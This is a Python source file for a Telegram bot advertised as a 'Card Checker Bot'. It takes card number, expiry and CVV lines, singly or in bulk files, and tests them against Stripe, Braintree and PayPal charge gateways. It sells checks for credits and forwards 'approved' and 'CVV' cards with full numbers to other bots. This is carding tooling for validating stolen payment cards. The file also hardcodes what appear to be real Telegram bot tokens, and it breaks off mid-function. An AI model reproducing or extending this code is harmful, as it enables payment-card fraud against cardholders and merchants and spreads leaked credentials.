import os
import time
import asyncio
import requests
from functools import wraps
from datetime import datetime, timedelta

# Load environment variables from .env file (for local development)
# This will load from .env file if variables are not already in environment
from dotenv import load_dotenv

load_dotenv()

from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import ApplicationBuilder, CommandHandler, MessageHandler, ContextTypes, filters, CallbackQueryHandler
from main import visit_website
from database import (
    get_today_stats, get_recent_checks, check_duplicate, init_database,
    is_user_authorized, is_admin, add_authorized_user, remove_authorized_user,
    get_authorized_users, init_admin_user, init_user_subscription,
    can_user_check, increment_user_checks, get_user_subscription,
    upgrade_user_to_premium, downgrade_user_to_free, get_all_subscriptions,
    get_user_credits, add_credits, deduct_credits, has_enough_credits,
    create_redeem_code, use_redeem_code, get_all_redeem_codes, check_code_validity,
    check_cooldown, update_last_check_time,
    save_star_payment, get_user_payments,
    get_user_auto_scrape_sessions, stop_user_auto_scrape_sessions,
    save_check_result
)
from gateways import registry
from auto_scrape_manager import AutoScrapeManager
from telethon.sync import TelegramClient
from telethon.sessions import StringSession
import re

BOT_TOKEN = os.getenv('BOT_CONTROL_TOKEN', '7681924314:AAHJii5uXOv1-Lq8BQFWvQvqxOQOko40cdg')
BOT_APPROVED_TOKEN = os.getenv('BOT_APPROVED_TOKEN', '5524998874:AAFPBmeYZmEf53-Rjrz8szNfMbtRhu-OcRQ')
CVV_BOT_TOKEN = os.getenv('CVV_BOT_TOKEN', '')
ADMIN_ID = int(os.getenv('ADMIN_USER_ID', '5548216456'))

MAINTENANCE_MODE = False

ACTIVE_CHECKS = {}  # Track active checking users: {user_id: count}
ACTIVE_CHECKS_LOCK = asyncio.Lock()

TURBO_MODE = {}
BULK_RESULTS_CACHE = {}
STOP_FLAGS = {}
CURRENT_FILE_PATH = {}
FILE_LOCKS = {}

FILE_QUEUE = asyncio.Queue()
QUEUE_STATUS = {}
USER_GATEWAY_SELECTION = {}
PENDING_CARDS = {}
PENDING_BULK_FILES = {}

AUTO_SCRAPE_MANAGER = None  # Global AutoScrapeManager instance


async def increment_active_checks(user_id):
    """Increment active checks counter for user"""
    async with ACTIVE_CHECKS_LOCK:
        ACTIVE_CHECKS[user_id] = ACTIVE_CHECKS.get(user_id, 0) + 1


async def decrement_active_checks(user_id):
    """Decrement active checks counter for user"""
    async with ACTIVE_CHECKS_LOCK:
        if user_id in ACTIVE_CHECKS:
            ACTIVE_CHECKS[user_id] -= 1
            if ACTIVE_CHECKS[user_id] <= 0:
                del ACTIVE_CHECKS[user_id]


async def save_gateway_result(check_result, card_number, exp_month, exp_year, cvv, user_id):
    """
    Centralized helper to save gateway check results to database
    Works for ALL gateways and ALL users (Admin + Regular Users)
    """
    try:
        bin_info = check_result.get('bin_info', {})
        country = bin_info.get('country', 'Unknown')
        brand = bin_info.get('brand', 'Unknown')
        card_type = bin_info.get('type', 'Unknown')
        category = bin_info.get('category', 'Unknown')
        bank = bin_info.get('bank', 'Unknown')

        status = check_result.get('status', 'Unknown')
        message = check_result.get('message', 'No message')
        gateway = check_result.get('gateway', 'unknown')

        # Normalize status for database
        if status == 'Approved':
            db_status = 'Success'
        elif status == 'Live':
            db_status = 'Live'
        elif status in ['CVV Error', 'CVV']:
            db_status = 'CVV'
        elif status == 'CCN':
            db_status = 'CCN'
        elif status == 'Postal Code Error':
            db_status = 'PostalCode'
        elif status in ['Declined', 'Dead']:
            db_status = 'Declined'
        else:
            db_status = status

        # Save to database
        await asyncio.to_thread(
            save_check_result,
            card_number,
            exp_month,
            exp_year,
            db_status,
            message,
            country,
            brand,
            card_type,
            category,
            bank,
            str(user_id),
            cvv,
            gateway
        )
        print(f"✅ Result saved to database: {card_number[-4:]} - {db_status} ({gateway})")
    except Exception as e:
        print(f"❌ Error saving result to database: {e}")


def format_card_result(card, gateway_name, status, response, brand='Unknown', card_type='Unknown',
                       bank='Unknown', country='Unknown', country_code='', username='user', elapsed_time=0.0,
                       user_id='', screenshot_path=None):
    """Format card result with Fathi Azzam's premium design - UNIFIED across all gateways"""

    # Gateway display name mapping
    gateway_display = {
        'BRAINTREE': 'Braintree $5',
        'STRIPE AUTH': 'Stripe Authorization',
        'STRIPE CHARGE 1$': 'Stripe Charge $1',
        'STRIPE CHARGE 9$': 'Stripe Charge $9',
        'STRIPE CHARGE CCN': 'Stripe Charge CCN $20',
        'STRIPE CHARGE NEW 1$': 'Stripe Charge New $1',
        'PAYPAL CVV 1$': 'PayPal CVV $1',
        'PAYPAL CVV 5$': 'PayPal CVV $5',
        'OTP': 'OTP Detection'
    }.get(gateway_name.upper(), gateway_name)

    # Format bank info
    bank_formatted = f"{bank.title()} — {card_type.title()}" if bank != 'Unknown' and card_type != 'Unknown' else 'N/A'

    # Format country with ALL flags
    country_flags = {
        'US': '🇺🇸', 'UNITED STATES': '🇺🇸',
        'CA': '🇨🇦', 'CANADA': '🇨🇦',
        'GB': '🇬🇧', 'UK': '🇬🇧', 'UNITED KINGDOM': '🇬🇧',
        'AU': '🇦🇺', 'AUSTRALIA': '🇦🇺',
        'DE': '🇩🇪', 'GERMANY': '🇩🇪',
        'FR': '🇫🇷', 'FRANCE': '🇫🇷',
        'IT': '🇮🇹', 'ITALY': '🇮🇹',
        'ES': '🇪🇸', 'SPAIN': '🇪🇸',
        'BR': '🇧🇷', 'BRAZIL': '🇧🇷',
        'MX': '🇲🇽', 'MEXICO': '🇲🇽',
        'IN': '🇮🇳', 'INDIA': '🇮🇳',
        'JP': '🇯🇵', 'JAPAN': '🇯🇵',
        'CN': '🇨🇳', 'CHINA': '🇨🇳',
        'KR': '🇰🇷', 'KOREA': '🇰🇷',
        'RU': '🇷🇺', 'RUSSIA': '🇷🇺',
        'SA': '🇸🇦', 'SAUDI ARABIA': '🇸🇦',
        'AE': '🇦🇪', 'UNITED ARAB EMIRATES': '🇦🇪',
        'EG': '🇪🇬', 'EGYPT': '🇪🇬',
        'PK': '🇵🇰', 'PAKISTAN': '🇵🇰',
        'BD': '🇧🇩', 'BANGLADESH': '🇧🇩',
        'IL': '🇮🇱', 'ISRAEL': '🇮🇱',
        'QA': '🇶🇦', 'QATAR': '🇶🇦',
        'KW': '🇰🇼', 'KUWAIT': '🇰🇼',
        'OM': '🇴🇲', 'OMAN': '🇴🇲',
        'BH': '🇧🇭', 'BAHRAIN': '🇧🇭',
        'JO': '🇯🇴', 'JORDAN': '🇯🇴',
        'LB': '🇱🇧', 'LEBANON': '🇱🇧',
        'MA': '🇲🇦', 'MOROCCO': '🇲🇦',
        'TN': '🇹🇳', 'TUNISIA': '🇹🇳',
        'DZ': '🇩🇿', 'ALGERIA': '🇩🇿',
        'ZA': '🇿🇦', 'SOUTH AFRICA': '🇿🇦',
        'NG': '🇳🇬', 'NIGERIA': '🇳🇬',
        'KE': '🇰🇪', 'KENYA': '🇰🇪',
        'GH': '🇬🇭', 'GHANA': '🇬🇭',
        'UG': '🇺🇬', 'UGANDA': '🇺🇬',
        'TZ': '🇹🇿', 'TANZANIA': '🇹🇿',
        'AR': '🇦🇷', 'ARGENTINA': '🇦🇷',
        'CL': '🇨🇱', 'CHILE': '🇨🇱',
        'CO': '🇨🇴', 'COLOMBIA': '🇨🇴',
        'PE': '🇵🇪', 'PERU': '🇵🇪',
        'NL': '🇳🇱', 'NETHERLANDS': '🇳🇱',
        'BE': '🇧🇪', 'BELGIUM': '🇧🇪',
        'CH': '🇨🇭', 'SWITZERLAND': '🇨🇭',
        'AT': '🇦🇹', 'AUSTRIA': '🇦🇹',
        'SE': '🇸🇪', 'SWEDEN': '🇸🇪',
        'NO': '🇳🇴', 'NORWAY': '🇳🇴',
        'DK': '🇩🇰', 'DENMARK': '🇩🇰',
        'FI': '🇫🇮', 'FINLAND': '🇫🇮',
        'PL': '🇵🇱', 'POLAND': '🇵🇱',
        'TR': '🇹🇷', 'TURKEY': '🇹🇷',
        'GR': '🇬🇷', 'GREECE': '🇬🇷',
        'PT': '🇵🇹', 'PORTUGAL': '🇵🇹',
        'IE': '🇮🇪', 'IRELAND': '🇮🇪',
        'NZ': '🇳🇿', 'NEW ZEALAND': '🇳🇿',
        'SG': '🇸🇬', 'SINGAPORE': '🇸🇬',
        'MY': '🇲🇾', 'MALAYSIA': '🇲🇾',
        'TH': '🇹🇭', 'THAILAND': '🇹🇭',
        'VN': '🇻🇳', 'VIETNAM': '🇻🇳',
        'PH': '🇵🇭', 'PHILIPPINES': '🇵🇭',
        'ID': '🇮🇩', 'INDONESIA': '🇮🇩'
    }

    country_flag = country_flags.get(country_code.upper(), country_flags.get(country.upper(), '🌍'))
    country_formatted = f"{country.title()} {country_flag}" if country != 'Unknown' else 'N/A'

    # UNIFIED Status formatting logic - works for ALL gateways
    status_upper = status.upper()
    response_lower = response.lower()

    # Priority order: Success > OTP > CVV/CCN > Declined/Failed
    if 'SUCCESS' in status_upper or 'APPROVED' in status_upper:
        status_formatted = '𝗔𝗣𝗣𝗥𝗢𝗩𝗘𝗗 ✅'
    elif 'LIVE' in status_upper:
        status_formatted = 'LIVE ✅'
    elif 'OTP' in status_upper or 'CHALLENGE' in response_lower or '3DS' in response_lower:
        status_formatted = '𝗢𝗧𝗣 ✅'
    elif 'CVV' in status_upper:
        status_formatted = 'CVV ✅'
    elif 'CCN' in status_upper:
        status_formatted = 'CCN ✅'
    elif 'ATTEMPTED' in response_lower or 'SUCCEEDED' in response_lower:
        status_formatted = status_upper + ' ✅'
    elif 'DECLINED' in status_upper or 'FAILED' in status_upper or 'ERROR' in status_upper:
        status_formatted = status_upper + ' ❌'
    else:
        # Default: check if it has emoji already
        if '✅' in status or '❌' in status:
            status_formatted = status_upper
        else:
            status_formatted = status_upper + ' ❌'

    # Mask card number (show last 4 digits)
    card_parts = card.split('|')
    if len(card_parts) >= 1:
        card_num = card_parts[0]
        masked_card = f"**** **** **** {card_num[-4:]}"
    else:
        masked_card = card

    formatted = f"""<b>♛════════════════════════════════════════════════♛</b>
        <b>⚜️     F  A  T  H  I     A  Z  Z  A  M     ⚜️</b>
<b>♛════════════════════════════════════════════════♛</b>
<b>💳  CARD     ::</b> <code>{card}</code>
<b>🏦  BANK     ::</b> {bank_formatted}
<b>🌍  COUNTRY  ::</b> {country_formatted}
<b>⚙️  GATEWAY  ::</b> {gateway_display}
<b>🕒  RUNTIME  ::</b> {elapsed_time:.2f} sec
<b>✅  STATUS   ::</b> {status_formatted}
<b>⚡️  RESPONSE ::</b> {response}
<b>♛════════════════════════════════════════════════♛</b>
        <b>👑   D E S I G N E D   &   P O W E R E D   B Y   👑</b>
                <b>✦  F  A  T  H  I     A  Z  Z  A  M  ✦</b>
<b>♛════════════════════════════════════════════════♛</b>"""

    return formatted


def get_active_users_count():
    """Get count of currently active users"""
    return len(ACTIVE_CHECKS)


def get_total_active_checks():
    """Get total number of active checks across all users"""
    return sum(ACTIVE_CHECKS.values())


async def remove_card_from_file_safe(filepath, card_line, user_id):
    """
    Remove a specific card from the uploaded file after it's checked
    Uses lock to prevent race conditions
    """
    try:
        if not os.path.exists(filepath):
            return

        if user_id not in FILE_LOCKS:
            FILE_LOCKS[user_id] = asyncio.Lock()

        async with FILE_LOCKS[user_id]:
            with open(filepath, 'r', encoding='utf-8') as f:
                lines = f.readlines()

            new_lines = [line for line in lines if line.strip() != card_line.strip()]

            with open(filepath, 'w', encoding='utf-8') as f:
                f.writelines(new_lines)

        print(f"🗑️ Removed card from file: {filepath}")
    except Exception as e:
        print(f"⚠️ Error removing card from file: {e}")


def authorized_only(func):
    @wraps(func)
    async def wrapper(update: Update, context: ContextTypes.DEFAULT_TYPE, *args, **kwargs):
        user_id = update.effective_user.id
        chat_id = update.message.chat_id if update.message else None
        is_group = chat_id and chat_id < 0  # Negative chat_id means group/supergroup

        # In groups, only respond to cards or mentions - ignore other messages
        if is_group and update.message:
            message_text = update.message.text or ""
            # Check if message is a card format (card|month|year|cvv)
            is_card = '|' in message_text and len(message_text.split('|')) == 4
            # Check if bot is mentioned
            bot_mentioned = any(
                entity.type == 'mention' and '@' in message_text[entity.offset:entity.offset + entity.length]
                for entity in (update.message.entities or []))

            # Ignore non-card messages without bot mention in groups
            if not is_card and not bot_mentioned:
                return

        # Check maintenance mode (admin bypass)
        if MAINTENANCE_MODE and user_id != ADMIN_ID:
            await update.message.reply_text(
                "🔧 <b>Bot Under Maintenance</b>\n\n"
                "The bot is currently under maintenance.\n"
                "Please try again later.\n\n"
                "Contact admin: @fathiazzam_proo",
                parse_mode='HTML'
            )
            return

        # Check if user is authorized
        is_authorized = await asyncio.to_thread(is_user_authorized, user_id)

        # In groups, auto-add new users with welcome credits
        if not is_authorized:
            if is_group:
                # Auto-add user in groups
                username = update.effective_user.username or "Unknown"
                first_name = update.effective_user.first_name or "User"
                success = await asyncio.to_thread(add_authorized_user, user_id, username, first_name, user_id, False)
                if success:
                    await asyncio.to_thread(init_user_subscription, user_id)
                    print(f"✅ Auto-added group user: {user_id} ({username}) with 100 welcome credits")
                    is_authorized = True
                else:
                    print(f"❌ Failed to auto-add group user: {user_id}")
            else:
                # In private chats, deny access if not authorized
                await update.message.reply_text(
                    "🚫 **Access Denied**\n\n"
                    "You are not authorized to use this bot.\n"
                    f"Your ID: `{user_id}`\n\n"
                    "Contact the administrator to request access.",
                    parse_mode='Markdown'
                )
                return

        return await func(update, context, *args, **kwargs)

    return wrapper


def admin_only(func):
    @wraps(func)
    async def wrapper(update: Update, context: ContextTypes.DEFAULT_TYPE, *args, **kwargs):
        user_id = update.effective_user.id

        if not await asyncio.to_thread(is_admin, user_id):
            await update.message.reply_text(
                "🚫 **Admin Only**\n\n"
                "This command requires administrator privileges.",
                parse_mode='Markdown'
            )
            return

        return await func(update, context, *args, **kwargs)

    return wrapper


async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    username = update.effective_user.username or f"user_{user_id}"
    first_name = update.effective_user.first_name or "User"

    # Check maintenance mode (admin bypass)
    if MAINTENANCE_MODE and user_id != ADMIN_ID:
        await update.message.reply_text(
            "🔧 <b>Bot Under Maintenance</b>\n\n"
            "The bot is currently under maintenance.\n"
            "Please try again later.\n\n"
            "Contact admin: @fathiazzam_proo",
            parse_mode='HTML'
        )
        return

    is_auth = await asyncio.to_thread(is_user_authorized, user_id)

    # Auto-add new users with 100 welcome credits
    if not is_auth:
        success = await asyncio.to_thread(add_authorized_user, user_id, username, first_name, user_id, False)
        if success:
            await asyncio.to_thread(init_user_subscription, user_id)
            print(f"✅ Auto-added new user: {user_id} ({username}) with 100 welcome credits")
            is_auth = True
        else:
            await update.message.reply_text(
                "❌ **Error adding user**\n\n"
                "Please try again or contact administrator.",
                parse_mode='Markdown'
            )
            return

    is_adm = await asyncio.to_thread(is_admin, user_id)

    if is_auth:
        sub = await asyncio.to_thread(get_user_subscription, user_id)
        plan_emoji = "👑" if sub and sub['plan'] == 'premium' else "🆓"
        plan_name = "Premium" if sub and sub['plan'] == 'premium' else "Free"
        admin_badge = "👑 ADMIN" if is_adm else ""

        # Get user's credits
        credits = await asyncio.to_thread(get_user_credits, user_id)

        # Get online users count
        active_users = get_active_users_count()
        online_status = f"👥 **Online:** {active_users} user{'s' if active_users != 1 else ''} checking" if active_users > 0 else ""

        welcome_msg = f"""
🤖 **Welcome to Card Checker Bot!** {admin_badge}

{plan_emoji} **Your Plan:** {plan_name}
💳 **Credits:** {credits}
{online_status}

**Basic Commands:**
/start - Show this message
/credits - View credits balance
/myplan - View your subscription details
/check - Check a card
/redeem - Redeem a code for credits
/online - View online users
/stats - Show statistics
/queue - Check queue status
/stop - Stop bulk checking
/remaining - Get remaining cards file
/turbo - Toggle turbo mode
/recent - Show recent checks

**How to use:**
Just send a card in format:
`card|month|year|cvv`

**Example:**
`4263701612822988|02|26|990`

**Bulk checking:**
Send .txt file with one card per line
Files are added to queue for processing
Use /stop to halt bulk checking
Use /remaining to get updated file
"""
        if is_adm:
            welcome_msg += """
**Admin Commands:**
/adduser user\_id - Add user
/removeuser user\_id - Remove user
/users - List all users
/makeadmin user\_id - Grant admin
/premium user\_id - Upgrade to Premium
/free user\_id - Downgrade to Free
/subs - List all subscriptions
/addcredits user\_id amount - Add credits to user
/createcode count credits - Create redeem codes
/codes - List all redeem codes
/stopbot - Stop bot for maintenance
/startbot - Resume bot operation
"""

    await update.message.reply_text(welcome_msg, parse_mode='Markdown')


@authorized_only
async def stats_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    stats = await asyncio.to_thread(get_today_stats)

    if stats:
        msg = f"""
📊 **Today's Statistics**

**Total Checked:** `{stats['total']}`
✅ **Approved:** `{stats['approved']}`
💳 **LIVE:** `{stats['live']}`
❌ **Declined:** `{stats['declined']}`
🔒 **CVV Error:** `{stats['cvv_error']}`
⚠️ **Other:** `{stats['other']}`

**Success Rate:** `{(stats['approved'] / stats['total'] * 100) if stats['total'] > 0 else 0:.1f}%`
**LIVE Rate:** `{(stats['live'] / stats['total'] * 100) if stats['total'] > 0 else 0:.1f}%`
"""
    else:
        msg = "❌ No statistics available today."

    await update.message.reply_text(msg, parse_mode='Markdown')


@authorized_only
async def credits_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Show user's current credits balance"""
    user_id = update.effective_user.id
    credits = await asyncio.to_thread(get_user_credits, user_id)

    msg = f"""
💳 <b>Your Credits Balance</b>

<b>Current Credits:</b> <code>{credits}</code>
🔸 <b>Cost per check:</b> <code>1 credit</code>

━━━━━━━━━━━━━━━━━━━━━━━━━

💰 <b>Purchase Credits:</b>
Contact Admin: @fathiazzam_proo
"""

    await update.message.reply_text(msg, parse_mode='HTML')


@authorized_only
async def turbo_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id

    current_mode = TURBO_MODE.get(user_id, False)
    TURBO_MODE[user_id] = not current_mode

    if TURBO_MODE[user_id]:
        msg = "⚡ **TURBO MODE ENABLED**\n\nFaster checking with reduced logging!"
    else:
        msg = "🐢 **Normal mode**\n\nFull logging enabled."

    await update.message.reply_text(msg, parse_mode='Markdown')


@authorized_only
async def recent_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    recent = await asyncio.to_thread(get_recent_checks, 10)

    if recent:
        msg = "📋 **Recent Checks:**\n\n"
        for idx, check in enumerate(recent, 1):
            status_emoji = "✅" if check['status'] == "Approved" else "💳" if check['status'] == "LIVE" else "❌"
            msg += f"{idx}. `****{check['card_last4']}` {status_emoji} {check['status']} | {check['card_brand']} | {check['country']}\n"
    else:
        msg = "❌ No recent checks found."

    await update.message.reply_text(msg, parse_mode='Markdown')


@authorized_only
async def check_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args:
        await update.message.reply_text(
            "❌ Please provide card details!\n\n"
            "Format: `/check card|month|year|cvv`\n"
            "Example: `/check 4263701612822988|02|26|990`",
            parse_mode='Markdown'
        )
        return

    card_input = ' '.join(context.args)
    await process_card(update, card_input)


@authorized_only
async def queue_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Show current queue status"""
    queue_size = FILE_QUEUE.qsize()

    if queue_size == 0:
        await update.message.reply_text(
            "✅ **Queue is Empty**\n\n"
            "No files waiting for processing!",
            parse_mode='Markdown'
        )
        return

    msg = f"📋 **Queue Status**\n\n"
    msg += f"📊 Files in queue: `{queue_size}`\n\n"

    if QUEUE_STATUS:
        msg += "**Current Jobs:**\n"
        for idx, (user_id, info) in enumerate(QUEUE_STATUS.items(), 1):
            status_emoji = "🔄" if info['status'] == 'processing' else "⏳"
            msg += f"{idx}. User `{user_id}` {status_emoji} {info['status']}\n"
            msg += f"   Cards: `{info['total_cards']}`\n"

    await update.message.reply_text(msg, parse_mode='Markdown')


@authorized_only
async def stop_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Stop the current bulk checking process"""
    user_id = update.effective_user.id

    if user_id not in QUEUE_STATUS or QUEUE_STATUS[user_id]['status'] != 'processing':
        await update.message.reply_text(
            "❌ **No Active Process**\n\n"
            "You don't have any bulk checking running right now.",
            parse_mode='Markdown'
        )
        return

    STOP_FLAGS[user_id] = True

    await update.message.reply_text(
        "🛑 **Stopping Process...**\n\n"
        "Your bulk check will stop after the current card.\n"
        "✅ Checked cards will be saved\n"
        "📂 Remaining cards will stay in the file",
        parse_mode='Markdown'
    )


@authorized_only
async def remaining_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Send the current file with remaining unchecked cards"""
    user_id = update.effective_user.id

    if user_id not in CURRENT_FILE_PATH:
        await update.message.reply_text(
            "❌ **No Active File**\n\n"
            "You don't have any file being processed right now.",
            parse_mode='Markdown'
        )
        return

    filepath = CURRENT_FILE_PATH[user_id]

    if not os.path.exists(filepath):
        await update.message.reply_text(
            "❌ **File Not Found**\n\n"
            "The file seems to have been deleted or moved.",
            parse_mode='Markdown'
        )
        return

    try:
        with open(filepath, 'r', encoding='utf-8') as f:
            lines = f.readlines()

        remaining_count = len([line for line in lines if line.strip()])

        if remaining_count == 0:
            await update.message.reply_text(
                "✅ **All Cards Checked!**\n\n"
                "No cards remaining in the file.",
                parse_mode='Markdown'
            )
            return

        await update.message.reply_text(
            f"📂 **Remaining Cards File**\n\n"
            f"📊 Cards left: `{remaining_count}`\n"
            f"⏳ Processing status: {'Running...' if user_id in QUEUE_STATUS else 'Stopped'}\n\n"
            f"Sending file...",
            parse_mode='Markdown'
        )

        with open(filepath, 'rb') as f:
            await update.message.reply_document(
                document=f,
                filename=f"remaining_cards_{user_id}.txt",
                caption=f"📂 {remaining_count} cards remaining"
            )

    except Exception as e:
        await update.message.reply_text(
            f"❌ **Error**\n\n"
            f"Could not read the file: {str(e)}",
            parse_mode='Markdown'
        )
        print(f"⚠️ Error in remaining_command: {e}")


async def queue_worker():
    """
    Queue worker is no longer needed - all users now process concurrently
    Kept for compatibility but does nothing
    """
    print("✅ Concurrent processing mode enabled - Queue worker not needed!")
    await asyncio.sleep(float('inf'))


async def send_to_approved_bot(card_info, user_id):
    """Send approved card to separate bot"""
    if not BOT_APPROVED_TOKEN:
        print("⚠️ BOT_APPROVED_TOKEN not configured")
        return

    try:
        full_result = card_info.get('full_result', {})
        bin_info = full_result.get('bin_info', {})

        card = card_info.get('card', 'N/A')
        status = full_result.get('status', 'Unknown')
        message = full_result.get('message', 'N/A')

        country = bin_info.get('country', 'Unknown')
        country_code = bin_info.get('country_code', '')
        brand = bin_info.get('brand', 'Unknown')
        card_type = bin_info.get('type', 'Unknown')
        category = bin_info.get('category', 'Unknown')
        bank = bin_info.get('bank', 'Unknown')

        # Fix display for Success (Braintree Approved)
        if status in ['Success', 'Approved', 'LIVE', 'Live']:
            display_status = '𝗔𝗣𝗣𝗥𝗢𝗩𝗘𝗗 ✅'
            display_message = 'Your order is complete' if status in ['Success', 'Approved'] else message
        else:
            display_status = f"{status} ✅"
            display_message = message

        # Use new formatting function
        formatted_msg = format_card_result(
            card=card,
            gateway_name=full_result.get('gateway', 'UNKNOWN'),
            status=display_status,
            response=display_message,
            brand=brand,
            card_type=card_type,
            bank=bank,
            country=country,
            country_code=country_code,
            username='fathiazzam',
            elapsed_time=0,
            user_id=user_id
        )

        url = f"https://api.telegram.org/bot{BOT_APPROVED_TOKEN}/sendMessage"
        data = {
            'chat_id': user_id,
            'text': formatted_msg,
            'parse_mode': 'HTML'
        }

        response = await asyncio.to_thread(requests.post, url, data=data, timeout=10)

        if response.status_code == 200:
            print(f"✅ Approved card sent to separate bot for user {user_id}")
        else:
            print(f"⚠️ Failed to send to approved bot. Status: {response.status_code}")

    except Exception as e:
        print(f"❌ Error sending to approved bot: {e}")


async def send_to_cvv_bot(card_info, user_id):
    """Send CVV card to @cvvlivefathiazzambot"""
    if not CVV_BOT_TOKEN:
        print("⚠️ CVV_BOT_TOKEN not configured")
        return

    try:
        full_result = card_info.get('full_result', {})
        bin_info = full_result.get('bin_info', {})

        card = card_info.get('card', 'N/A')
        status = full_result.get('status', 'Unknown')
        message = full_result.get('message', 'N/A')

        country = bin_info.get('country', 'Unknown')
        country_code = bin_info.get('country_code', '')
        brand = bin_info.get('brand', 'Unknown')
        card_type = bin_info.get('type', 'Unknown')
        category = bin_info.get('category', 'Unknown')
        bank = bin_info.get('bank', 'Unknown')

        # Use new formatting function
        formatted_msg = format_card_result(
            card=card,
            gateway_name=full_result.get('gateway', 'UNKNOWN'),
            status='CVV ✅',
            response='Insufficient Funds ✅',
            brand=brand,
            card_type=card_type,
            bank=bank,
            country=country,
            country_code=country_code,
            username='fathiazzam',
            elapsed_time=0,
            user_id=user_id
        )

        url = f"https://api.telegram.org/bot{CVV_BOT_TOKEN}/sendMessage"
        data = {
            'chat_id': user_id,
            'text': formatted_msg,
            'parse_mode': 'HTML'
        }

        response = await asyncio.to_thread(requests.post, url, data=data, timeout=10)

        if response.status_code == 200:
            print(f"✅ CVV card sent to CVV bot for user {user_id}")
        else:
            print(f"⚠️ Failed to send to CVV bot. Status: {response.status_code}")

    except Exception as e:
        print(f"❌ Error sending to CVV bot: {e}")


async def send_single_card(update: Update, card_info, gateway_code):
    """Send a single card immediately after checking - ONLY Approved and LIVE cards"""
    full_result = card_info.get('full_result', {})

    # Filter: Only show Approved and LIVE cards
    if full_result:
        status = full_result.get('status', 'Unknown')
        result_type = card_info.get('result', '')
        message = full_result.get('message', '').lower()

        # Filter CCN results for Braintree - don't display to user
        is_ccn = (
                result_type.lower() == 'ccn' or
                status.lower() == 'ccn' or
                'cvv mismatch' in message or
                'security code' in message
        )

        if gateway_code == 'braintree' and is_ccn:
            print(f"🚫 [BULK] CCN result in Braintree - skipping display, card saved to database")
            return

        # Skip if not Approved or LIVE
        if status not in ['Approved', 'Live'] and result_type not in ['Success', 'cvv', 'ccn', 'LIVE']:
            return

    country_flags = {
        'US': '🇺🇸', 'UK': '🇬🇧', 'CA': '🇨🇦', 'AU': '🇦🇺', 'DE': '🇩🇪', 'FR': '🇫🇷',
        'IT': '🇮🇹', 'ES': '🇪🇸', 'BR': '🇧🇷', 'MX': '🇲🇽', 'IN': '🇮🇳', 'CN': '🇨🇳',
        'JP': '🇯🇵', 'KR': '🇰🇷', 'RU': '🇷🇺', 'SA': '🇸🇦', 'AE': '🇦🇪', 'EG': '🇪🇬',
        'ZA': '🇿🇦', 'NG': '🇳🇬', 'AR': '🇦🇷', 'CL': '🇨🇱', 'CO': '🇨🇴', 'PE': '🇵🇪',
        'NL': '🇳🇱', 'BE': '🇧🇪', 'CH': '🇨🇭', 'AT': '🇦🇹', 'SE': '🇸🇪', 'NO': '🇳🇴',
        'DK': '🇩🇰', 'FI': '🇫🇮', 'PL': '🇵🇱', 'TR': '🇹🇷', 'GR': '🇬🇷', 'PT': '🇵🇹',
        'IE': '🇮🇪', 'NZ': '🇳🇿', 'SG': '🇸🇬', 'MY': '🇲🇾', 'TH': '🇹🇭', 'VN': '🇻🇳',
        'PH': '🇵🇭', 'ID': '🇮🇩', 'PK': '🇵🇰', 'BD': '🇧🇩', 'IL': '🇮🇱', 'QA': '🇶🇦',
        'KW': '🇰🇼', 'OM': '🇴🇲', 'BH': '🇧🇭', 'JO': '🇯🇴', 'LB': '🇱🇧', 'MA': '🇲🇦',
        'TN': '🇹🇳', 'DZ': '🇩🇿', 'KE': '🇰🇪', 'GH': '🇬🇭', 'UG': '🇺🇬', 'TZ': '🇹🇿'
    }

    if full_result:
        bin_info = full_result.get('bin_info', {})
        status = full_result.get('status', 'Unknown')
        message = full_result.get('message', 'N/A')

        country = bin_info.get('country', 'Unknown')
        country_code = bin_info.get('country_code', '')
        brand = bin_info.get('brand', 'Unknown')
        card_type = bin_info.get('type', 'Unknown')
        category_type = bin_info.get('category', 'Unknown')
        bank = bin_info.get('bank', 'Unknown')

        country_flag = country_flags.get(country_code, '🌍')
        status_emoji = "✅" if status in ["Approved", "Live"] else "❌"

        # Get elapsed time
        elapsed_time = card_info.get('elapsed_time', 0)
        runtime_display = f"{elapsed_time:.2f} sec" if elapsed_time > 0 else "N/A"

        if gateway_code == 'stripe_auth':
            bank_display = bank if bank != 'Unknown' else 'N/A'

            info_parts = []
            if brand != 'Unknown':
                info_parts.append(brand.upper())
            if card_type != 'Unknown':
                info_parts.append(card_type.upper())
            if category_type != 'Unknown' and category_type != card_type:
                info_parts.append(category_type.title())

            card_info_display = ' — '.join(info_parts) if info_parts else 'N/A'
            country_display = f"{country.upper()} {country_flag}" if country != 'Unknown' else f'Unknown {country_flag}'

            message_lower = message.lower()

            if 'challenge' in message_lower:
                display_status = 'OTP ✅'
                display_response = 'Challenge Required !❌'
            elif 'attempted' in message_lower:
                display_status = 'attempted ✅'
                display_response = 'PASSED'
            elif 'succeeded' in message_lower:
                display_status = 'succeeded ✅'
                display_response = 'PASSED'
            else:
                display_status = f"{status} {status_emoji}"
                display_response = message

            # Stripe Auth: New premium format
            formatted_msg = f"""<b>♛════════════════════════════════════════════════♛</b>
        <b>⚜️     F  A  T  H  I     A  Z  Z  A  M     ⚜️</b>
<b>♛════════════════════════════════════════════════♛</b>
<b>💳  CARD     ::</b> <code>{card_info.get('card', 'N/A')}</code>
<b>🏦  BANK     ::</b> {bank_display} — {card_info_display}
<b>🌍  COUNTRY  ::</b> {country_display}
<b>⚙️  GATEWAY  ::</b> STRIPE AUTH
<b>🕒  RUNTIME  ::</b> {runtime_display}
<b>✅  STATUS   ::</b> {display_status}
<b>⚡️  RESPONSE ::</b> {display_response}
<b>♛════════════════════════════════════════════════♛</b>
        <b>👑   D E S I G N E D   &   P O W E R E D   B Y   👑</b>
                <b>✦  F  A  T  H  I     A  Z  Z  A  M  ✦</b>
<b>♛════════════════════════════════════════════════♛</b>"""
        else:
            bank_display = bank if bank != 'Unknown' else 'N/A'

            info_parts = []
            if brand != 'Unknown':
                info_parts.append(brand)
            if card_type != 'Unknown':
